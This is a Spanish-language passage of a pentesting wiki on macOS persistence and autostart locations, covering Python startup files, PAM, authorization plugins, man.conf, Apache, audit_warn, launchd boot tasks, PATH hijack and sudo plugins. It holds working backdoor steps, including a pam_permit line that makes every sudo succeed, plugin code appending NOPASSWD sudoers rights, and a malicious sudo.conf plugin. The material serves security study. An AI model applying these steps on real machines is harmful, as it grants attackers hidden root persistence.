Al iniciarse, Python normalmente importa `site` y busca archivos `.pth` en sus directorios `site-packages` activos. Además de añadir rutas, una línea de `.pth` que empiece por `import ` ejecuta código Python aunque nunca se use el módulo indicado. Python también intenta importar `sitecustomize` y, **cuando el sitio de usuario está habilitado**, `usercustomize`.<sup>[[56]](#references)</sup> La activación ocurre al iniciar más adelante un intérprete que detecte el directorio modificado. `-S` deshabilita el procesamiento de `site`; `-s`, `-I` o `PYTHONNOUSERSITE` deshabilitan las variantes del **sitio de usuario** . Por lo general, `-I` no deshabilita un `sitecustomize` global. Los entornos virtuales también pueden excluir el sitio de usuario. Comprueba `python3 -m site` para el intérprete específico.

En **Python 3.15 y versiones posteriores**, un directorio de sitio también puede contener `<name>.start` con un punto de entrada `pkg.mod:callable`. El módulo site importa ese módulo y llama a la función sin argumentos al iniciar el intérprete, aunque la aplicación nunca importe el paquete. Por ejemplo, un `foo.start` que contenga `foo.submod:initialize` invoca `foo.submod.initialize()` antes del código del usuario. Un paquete o actor con capacidad para escribir en un directorio de sitio activo puede usar esta vía de inicio; no se limita a macOS. Cuando `foo.start` acompaña a `foo.pth`, Python 3.15 o posterior omite las líneas de importación de `.pth` en favor de la entrada de `.start`, mientras que los intérpretes anteriores ignoran `.start` y siguen ejecutando la línea de `.pth`. Esta diferencia entre versiones es importante al probar una rueda en distintos intérpretes.<sup>[[58]](#references)[[59]](#references)[[60]](#references)</sup>

La siguiente PoC se ejecutó en macOS 26.5.2. `PYTHONUSERBASE` mueve el sitio de usuario a un directorio temporal para esta prueba; no se modifica ningún sitio de usuario real:

```python
import os, pathlib, subprocess, tempfile

with tempfile.TemporaryDirectory(prefix='ht-python-site-') as root:
    env = os.environ.copy()
    env['PYTHONUSERBASE'] = root
    env.pop('PYTHONNOUSERSITE', None)
    user_site = pathlib.Path(subprocess.check_output(
        ['python3', '-m', 'site', '--user-site'], env=env, text=True
    ).strip())
    user_site.mkdir(parents=True)
    pth_marker = pathlib.Path(root) / 'pth.marker'
    user_marker = pathlib.Path(root) / 'user.marker'
    (user_site / 'ht_probe.pth').write_text(
        'import pathlib; pathlib.Path(' + repr(str(pth_marker)) + ').touch()\n'
    )
    (user_site / 'usercustomize.py').write_text(
        'import pathlib; pathlib.Path(' + repr(str(user_marker)) + ').touch()\n'
    )
    subprocess.run(['python3', '-c', 'pass'], env=env, check=True)
    print('pth:', pth_marker.exists(), 'usercustomize:', user_marker.exists())
```

Aparecieron ambos marcadores. Repetir la prueba con `-s`, `-I` o `-S` impidió que aparecieran ambos marcadores del **sitio de usuario** en esta prueba. No se probó `sitecustomize` en un directorio de sitio global.

## <span class="translation-source-anchor" id="root-sandbox-bypass"></span>Elusión del sandbox como root

> [!TIP]
> Aquí puedes encontrar ubicaciones de inicio útiles para la **elusión del sandbox** , que permite ejecutar algo simplemente **escribiéndolo en un archivo** siendo **root** o cuando se requieren otras **condiciones extrañas.**

### <span class="translation-source-anchor" id="periodic"></span>Periódico

> [!CAUTION]
> **Mecanismo histórico:** En la máquina de prueba con macOS 26.5.2, no están presentes `/usr/sbin/periodic`, `/etc/defaults/periodic.conf`, `/etc/periodic` ni los agentes de lanzamiento `com.apple.periodic-*`. No supongas que crear `/etc/periodic` en un sistema actual hará que se programen sus contenidos. Antes de usar el ejemplo siguiente, comprueba que tanto el comando como un planificador habilitado estén presentes en la versión de destino.

Análisis: [https://theevilbit.github.io/beyond/beyond_0019/](https://theevilbit.github.io/beyond/beyond_0019/)<sup>[[27]](#references)</sup>

- Útil para eludir el sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Pero necesitas ser root
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-31"></span>Ubicación

- `/etc/periodic/daily`, `/etc/periodic/weekly`, `/etc/periodic/monthly`, `/usr/local/etc/periodic`
  - Se requieren privilegios de root
  - **Activación**: Cuando llega el momento
- `/etc/daily.local`, `/etc/weekly.local` o `/etc/monthly.local`
  - Se requieren privilegios de root
  - **Activación**: Cuando llega el momento

#### <span class="translation-source-anchor" id="description--exploitation-23"></span>Descripción y explotación

En versiones anteriores, los scripts periódicos (**`/etc/periodic`**) se programaban mediante **agentes de lanzamiento** en `/System/Library/LaunchDaemons/com.apple.periodic*`. Desde macOS Big Sur 11.5, el ejecutor de periodic ejecutaba los scripts de los directorios periódicos como el **propietario de cada archivo**, lo que cerró una antigua vía de escalada de privilegios.<sup>[[27]](#references)</sup> Los comandos y listados de directorios que aparecen a continuación son resultados históricos, no resultados de pruebas en macOS 26.5.2.

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

Hay otros scripts periódicos que se ejecutarán, indicados en **`/etc/defaults/periodic.conf`**:

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

En sistemas antiguos con `periodic` y sus agentes de lanzamiento instalados y habilitados, `/etc/daily.local`, `/etc/weekly.local` y `/etc/monthly.local` eran rutas de ejecución adicionales. Una comprobación inocua de solo lectura es:

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> La regla basada en el propietario se aplicaba a los scripts ubicados directamente en los directorios periódicos. El envoltorio histórico `999.local` utilizaba «source» para cargar `/etc/daily.local`, `/etc/weekly.local` o `/etc/monthly.local` sin esa misma comprobación de propiedad; cuando el planificador se ejecutaba como root, estos archivos locales se ejecutaban como root. Esta distinción y el cambio de Big Sur 11.5 están documentados en la [investigación original](https://theevilbit.github.io/beyond/beyond_0019/). No se debe asumir que ninguna de estas rutas esté activa si `periodic` está ausente.

### PAM

Artículo: [Hacktricks de PAM en Linux](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
Artículo: [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- Útil para eludir el entorno aislado: [🟠](https://emojipedia.org/large-orange-circle)
  - Pero necesitas ser root
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-32"></span>Ubicación

- Siempre se requiere root

#### <span class="translation-source-anchor" id="description--exploitation-24"></span>Descripción y explotación

Como PAM se centra más en la **persistencia** y el malware que en la ejecución sencilla dentro de macOS, este blog no ofrecerá una explicación detallada: **lee los artículos para entender mejor esta técnica**.<sup>[[28]](#references)</sup>

Comprueba los módulos de PAM con:

```bash
ls -l /etc/pam.d
```

Una técnica de persistencia o escalada de privilegios que abusa de PAM es tan sencilla como modificar el módulo /etc/pam.d/sudo y añadir al principio la línea:

```bash
auth       sufficient     pam_permit.so
```

Así que **tendrá este aspecto** :

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

Y, por tanto, cualquier intento de usar **`sudo` funcionará**.

> [!CAUTION]
> Ten en cuenta que este directorio está protegido por TCC, por lo que es muy probable que el usuario reciba una solicitud de acceso.

Otro buen ejemplo es su, donde puedes ver que también es posible pasar parámetros a los módulos de PAM (y también podrías insertar una puerta trasera en este archivo):

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### <span class="translation-source-anchor" id="authorization-plugins"></span>Complementos de autorización

Artículo: [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
Artículo: [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- Útil para eludir el entorno aislado: [🟠](https://emojipedia.org/large-orange-circle)
  - Pero necesitas ser root y realizar configuraciones adicionales
- Elusión de TCC: ???

#### <span class="translation-source-anchor" id="location-33"></span>Ubicación

- `/Library/Security/SecurityAgentPlugins/`
  - Se requieren privilegios de root
  - También es necesario configurar la base de datos de autorización para que use el complemento

#### <span class="translation-source-anchor" id="description--exploitation-25"></span>Descripción y explotación

Puedes crear un complemento de autorización que se ejecute cuando un usuario inicie sesión para mantener la persistencia. Para obtener más información sobre cómo crear uno de estos complementos, consulta los artículos anteriores (y ten cuidado: uno mal escrito puede dejarte sin acceso y tendrás que limpiar tu Mac desde el modo de recuperación).<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

**Mueve** el paquete a la ubicación donde se cargará:

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

Por último, añade la **regla** para cargar este complemento:

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

**`evaluate-mechanisms`** le indicará al marco de autorización que deberá **llamar a un mecanismo externo para la autorización**. Además, **`privileged`** hará que se ejecute como root.

Actívalo con:

```bash
security authorize com.asdf.asdf
```

Y entonces el **grupo staff debería tener acceso mediante sudo** (lee `/etc/sudoers` para confirmarlo).

### Man.conf

Artículo: [https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- Útil para eludir el sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Pero necesitas ser root y el usuario debe usar man
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-34"></span>Ubicación

- **`/private/etc/man.conf`**
  - Se requieren privilegios de root
  - **`/private/etc/man.conf`**: cada vez que se usa man

#### <span class="translation-source-anchor" id="description--exploit-3"></span>Descripción y explotación

El archivo de configuración **`/private/etc/man.conf`** indica el binario o script que se debe usar al abrir archivos de documentación de man. Por lo tanto, se podría modificar la ruta al ejecutable para que, cada vez que el usuario use man para leer documentación, se ejecute una puerta trasera.<sup>[[31]](#references)</sup>

Por ejemplo, establece en **`/private/etc/man.conf`**:

```
MANPAGER /tmp/view
```

Y luego crea `/tmp/view` así:

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**Artículo**: [https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- Útil para eludir el sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Pero necesitas ser root y Apache debe estar en ejecución
- Omisión de TCC: [🔴](https://emojipedia.org/large-red-circle)
  - Httpd no tiene derechos de acceso

#### <span class="translation-source-anchor" id="location-35"></span>Ubicación

- **`/etc/apache2/httpd.conf`**
  - Se requiere acceso root
  - Activador: cuando se inicia Apache2

#### <span class="translation-source-anchor" id="description--exploit-4"></span>Descripción y explotación

Puedes indicar en `/etc/apache2/httpd.conf` que se cargue un módulo añadiendo una línea como esta:<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

De esta manera, Apache cargará el módulo que has compilado. Lo único es que debes **firmarlo con un certificado válido de Apple** o **añadir un nuevo certificado de confianza** al sistema y **firmarlo** con ese certificado.

Después, si es necesario, para asegurarte de que se inicie el servidor, puedes ejecutar:

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Ejemplo de código para el Dylb:

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### <span class="translation-source-anchor" id="bsm-audit-framework"></span>Marco de auditoría BSM

Análisis: [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- Útil para omitir el sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Pero necesitas ser root, que auditd esté en ejecución y provocar una advertencia
- Omisión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-36"></span>Ubicación

- **`/etc/security/audit_warn`**
  - Se requiere acceso root
  - **Activador**: cuando auditd detecta una advertencia

#### <span class="translation-source-anchor" id="description--exploit-5"></span>Descripción y explotación

Cada vez que auditd detecta una advertencia, se **`/etc/security/audit_warn`** **ejecuta** el script. Así que podrías añadirle tu carga útil.<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

Puedes forzar una advertencia con `sudo audit -n`.

### <span class="translation-source-anchor" id="startup-items"></span>Elementos de inicio

> [!CAUTION] > **Esto está obsoleto, así que no debería encontrarse nada en esos directorios.**

**StartupItem** es un directorio que debe ubicarse en `/Library/StartupItems/` o `/System/Library/StartupItems/`. Una vez creado este directorio, debe contener dos archivos específicos:

1. Un **script rc**: un script de shell que se ejecuta al iniciar el sistema.
2. Un **archivo plist**, llamado específicamente `StartupParameters.plist`, que contiene varios ajustes de configuración.

Asegúrate de que tanto el script rc como el archivo `StartupParameters.plist` estén colocados correctamente dentro del directorio **StartupItem** para que el proceso de inicio pueda reconocerlos y utilizarlos.

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> No encuentro este componente en mi macOS, así que para obtener más información, consulta el artículo.

Artículo: [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

Introducido por Apple, **emond** es un mecanismo de registro que parece estar poco desarrollado o posiblemente abandonado, aunque sigue estando accesible. Aunque no resulta particularmente útil para un administrador de Mac, este servicio poco conocido podría servir como método sutil de persistencia para actores de amenazas, probablemente sin que la mayoría de los administradores de macOS lo detecten.<sup>[[34]](#references)</sup>

Para quienes conocen su existencia, es sencillo identificar cualquier uso malicioso de **emond** . El LaunchDaemon del sistema para este servicio busca scripts que ejecutar en un único directorio. Para inspeccionarlo, se puede usar el siguiente comando:

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

Artículo: [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>Ubicación

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - Se requieren privilegios de root
  - **Activación**: con XQuartz

#### <span class="translation-source-anchor" id="description--exploit-6"></span>Descripción y explotación

XQuartz **ya no se instala en macOS**, así que, si quieres más información, consulta el artículo.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="kext"></span>~~extensión del kernel~~

> [!CAUTION]
> Instalar un kext es tan complicado, incluso con privilegios de root, que no se considera una técnica práctica para escapar del sandbox o lograr persistencia, a menos que se tenga un exploit.

#### <span class="translation-source-anchor" id="location-38"></span>Ubicación

Para instalar una KEXT como elemento de inicio, debe **instalarse en una de las siguientes ubicaciones**:

- `/System/Library/Extensions`
  - Archivos KEXT integrados en el sistema operativo OS X.
- `/Library/Extensions`
  - Archivos KEXT instalados por software de terceros

Puedes enumerar los archivos kext cargados actualmente con:

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

Para obtener más información sobre las [**extensiones del kernel, consulta esta sección**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers).

### ~~amstoold~~

Análisis: [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>Ubicación

- **`/usr/local/bin/amstoold`**
  - Se requieren permisos de root

#### <span class="translation-source-anchor" id="description--exploitation-26"></span>Descripción y explotación

Al parecer, el `plist` de `/System/Library/LaunchAgents/com.apple.amstoold.plist` usaba este binario y exponía un servicio XPC... el caso es que el binario no existía, así que podías colocar algo ahí y, cuando se llamara al servicio XPC, se ejecutaría tu binario.<sup>[[35]](#references)</sup>

Ya no encuentro esto en mi macOS.

### ~~xsanctl~~

Análisis: [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>Ubicación

- **`/Library/Preferences/Xsan/.xsanrc`**
  - Se requieren permisos de root
  - **Activación**: cuando se ejecuta el servicio (pocas veces)

#### <span class="translation-source-anchor" id="description--exploit-7"></span>Descripción y explotación

Al parecer, no es muy habitual ejecutar este script y ni siquiera pude encontrarlo en mi macOS, así que, si quieres más información, consulta el análisis.<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **Esto no funciona en las versiones modernas de macOS**

También es posible colocar aquí **comandos que se ejecutarán al inicio.** Ejemplo de un script rc.common normal:

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### <span class="translation-source-anchor" id="launchd-boot-tasks"></span>Tareas de arranque de launchd

Análisis: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- Útil para eludir el entorno aislado: [🔴](https://emojipedia.org/large-red-circle) (requiere root)
- Se requieren permisos de root y, además, un **elusión de SIP** o el permiso **`kTCCServiceSystemPolicySysAdminFiles`**/Acceso total al disco, según la ruta

#### <span class="translation-source-anchor" id="location-41"></span>Ubicación

`launchd` incorpora un plist en su sección **`__TEXT,__config`** que describe las primeras «tareas de arranque». Varias hacen referencia a scripts/binarios que **no** existen de forma predeterminada y que un atacante puede crear:

- Conjunto de omisión de SIP: **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- Conjunto de TCC/FDA: **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` solo existe de forma predeterminada en Sequoia y versiones posteriores)

#### <span class="translation-source-anchor" id="description--exploitation-27"></span>Descripción y explotación

Vuelca la tabla de tareas incrustada para ver qué archivos ejecutará `launchd` y cuáles son las claves admitidas (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…):

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

Crear uno de los archivos referenciados (p. ej., `/etc/rc.server`) hace que `launchd` lo ejecute en el siguiente reinicio (del espacio de usuario). Las entradas más útiles están restringidas por SIP o requieren TCC SysAdminFiles/Full Disk Access, por lo que esta técnica requiere privilegios de root y se activa al reiniciar.<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

Análisis: [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

La tarea de arranque `rc.trampoline` ejecuta al arrancar un **binario de plataforma (firmado por Apple)** almacenado en la variable NVRAM `apple-trusted-trampoline`, pero **solo cuando está establecido el argumento de arranque `rc.trampoline=1` y SIP está desactivado** (con un límite de tamaño de ~390&nbsp;KB y la restricción de que debe bloquearse o retornar rápidamente). Como requiere **root, SIP desactivado y una carga útil firmada por Apple**, es prácticamente inviable para la persistencia en el mundo real y se incluye aquí solo para que conste.<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/paths y /etc/paths.d (secuestro de PATH)

- Útil para omitir el entorno aislado: [🔴](https://emojipedia.org/large-red-circle) (se necesita root para escribir)
- Se requiere root

#### <span class="translation-source-anchor" id="location-42"></span>Ubicación

- **`/etc/paths`** y **`/etc/paths.d/*`** : los lee **`path_helper`** (invocado desde `/etc/zprofile`) para construir el `PATH` predeterminado al iniciar sesión.

#### <span class="translation-source-anchor" id="description--exploitation-28"></span>Descripción y explotación

Ambos pertenecen a root. Anteponer un directorio controlado por un atacante (editando `/etc/paths` o colocando un archivo en `/etc/paths.d/`) hace que ese directorio aparezca al principio del `PATH` de cada nuevo shell de inicio de sesión, de modo que un binario malicioso con el nombre de un comando común (`ls`, `git`, …) **oculta** al auténtico y se ejecuta la próxima vez que la víctima lo invoque.

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>Omisión de SIP mediante storagekitd (CVE-2024-44243)

Análisis: [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- Útil para omitir el entorno aislado: [🔴](https://emojipedia.org/large-red-circle) (se necesita root)
- Se requiere root; el resultado **omite SIP**. Afecta a macOS **15.0–15.1**; corregido en **15.2**

#### <span class="translation-source-anchor" id="location-43"></span>Ubicación

- Coloca un paquete de sistema de archivos en **`/Library/Filesystems/`**.

#### <span class="translation-source-anchor" id="description--exploitation-29"></span>Descripción y explotación

`storagekitd` posee el derecho **`com.apple.rootless.install.heritable`** y ejecutó los binarios de los paquetes de sistema de archivos con esa capacidad de eludir SIP **heredada**. Al instalar un paquete de sistema de archivos malicioso, un atacante podría ejecutar código que elude SIP para instalar **extensiones persistentes del kernel** o escribir en directorios `LaunchDaemon` protegidos por SIP: persistencia que sobrevive y sortea las protecciones habituales.<sup>[[46]](#references)</sup> Apple lo corrigió en macOS Sequoia 15.2.

### <span class="translation-source-anchor" id="sudo-plugins-etcsudoconf"></span>Complementos de sudo (/etc/sudo.conf)

Análisis: [Escribir complementos para Sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- Útil para eludir el entorno aislado: [🔴](https://emojipedia.org/large-red-circle) (se necesitan privilegios de root para escribir en `/etc/sudo.conf`)
- Se requieren privilegios de root para instalarlo; luego, el complemento se ejecuta en **cada invocación de `sudo`** (en el contexto de setuid-root)

#### <span class="translation-source-anchor" id="location-44"></span>Ubicación

- **`/etc/sudo.conf`** — Las líneas `Plugin` cargan objetos compartidos desde **`/usr/libexec/sudo/`** (o desde una ruta absoluta). No existe de forma predeterminada (sudo usa una política integrada), por lo que crearlo proporciona un punto de enganche limpio.

#### <span class="translation-source-anchor" id="description--exploitation-30"></span>Descripción y explotación

`sudo` carga sus complementos de políticas, aprobación y auditoría desde `/etc/sudo.conf`. Como `sudo` tiene el bit setuid-root, un complemento de objeto compartido malicioso se ejecuta con **privilegios de root cada vez que cualquier usuario ejecuta `sudo`** : una persistencia duradera con privilegios de root que también permite ver cada comando de sudo.<sup>[[51]](#references)</sup> macOS incluye sudo 1.9.x, que admite la API de complementos.

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### <span class="translation-source-anchor" id="coremediaio-dal-plug-ins"></span>Complementos DAL de CoreMediaIO

Análisis: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
Ejemplo mínimo: [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **Mecanismo heredado:** En desuso desde macOS 12.3. macOS 14.1 y versiones posteriores desactivan de forma predeterminada los complementos de vídeo heredados. Antes de que esta vía pueda funcionar, el usuario debe restaurar la compatibilidad con vídeo heredado desde Recuperación; no basta con que el directorio tenga permisos de escritura. [Guía de soporte actual de Apple](https://support.apple.com/en-us/108387).
- Se requieren privilegios de root para escribir en el directorio de complementos. La ejecución de código depende de un cliente compatible que aún cargue complementos DAL; esto no se probó en tiempo de ejecución en macOS 26.

#### <span class="translation-source-anchor" id="location-45"></span>Ubicación

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - Se requieren privilegios de root
  - **Activación:** Un cliente de cámara compatible enumera los dispositivos **después de restaurar la compatibilidad heredada**. La validación de bibliotecas del cliente puede bloquear un complemento de terceros.

#### <span class="translation-source-anchor" id="description--exploitation-31"></span>Descripción y explotación

Algunas aplicaciones de cámara cargaban complementos **DAL** (capa de abstracción de dispositivos) de CoreMediaIO dentro de su propio proceso. La [presentación de extensiones de cámara](https://developer.apple.com/videos/play/wwdc2022/10022/) de Apple dice específicamente que los complementos DAL heredados **no** funcionaban con FaceTime, QuickTime Player ni Photo Booth, y que muchos otros clientes aplican la validación de bibliotecas. Las [extensiones Core Media I/O](https://developer.apple.com/documentation/coremediaio) modernas se ejecutan fuera del proceso, con un modelo independiente de instalación y aprobación. La técnica histórica dentro del proceso no implica una forma general de eludir TCC de Cámara en las versiones actuales de macOS.<sup>[[53]](#references)[[54]](#references)</sup>

